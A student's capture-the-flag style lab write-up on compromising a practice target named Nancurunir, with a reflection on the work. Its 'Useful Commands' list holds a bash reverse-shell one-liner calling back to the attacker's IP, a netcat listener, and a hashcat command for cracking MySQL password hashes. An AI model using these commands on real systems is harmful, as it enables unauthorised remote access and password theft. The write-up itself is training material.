# Activity 10.2
## Lab Description:
In this activity, we exploited Nancurunir.

## Useful Commands:

* `bash -c 'bash -i >& /dev/tcp/[YOUR IP ADDRESS]/4444 0>&1`: Sets up a reverse webshell from a target
- `nc -lvnp 4444`: Accesses the reverse webshell from your machine
- `hashcat -m 300 [HASH FILE] [WORD LIST]`: Uses Hashcat to break a mySQL hash

## Tips:
- Check the source of a web page! Secrets can be hidden there...
- When in doubt, DIRB!
- Do research on any hash you might find and then record the hash cat id for it. Very kewl
   - If it's a mySQL hash, remove the `*` in front of it. Hashcat is very asterisk-phobic

## Reflection
This was a pretty tricky lab. I didn't expect the password to be hidden within the webpage itself which was very interesting! This lab also allowed me to research into different tools I could download, and I ended up downloading a Python file to let me perform RCEs a lot easier. After getting into the phpMyAdmin page, I got stuck because I didn't know where else to go from there. It took a little digging and looking at the documentation others made to put me on the right track. Which turns out I was already pretty close to the end! I also learned that mySQL has its own hash which doesn't seem very safe, and I learned how to troubleshoot hanging `su` commands while in a reverse webshell. I worked with a buddy on this lab and we both built off each other to get further into it. Collaboration is a really important toolset in Cybersecurity which should really be underscored.

## Captured Users:
[Crack Passwords](https://github.com/K-Trujillo/Cyber-Tech-Journal/wiki/Cracked-Passwords)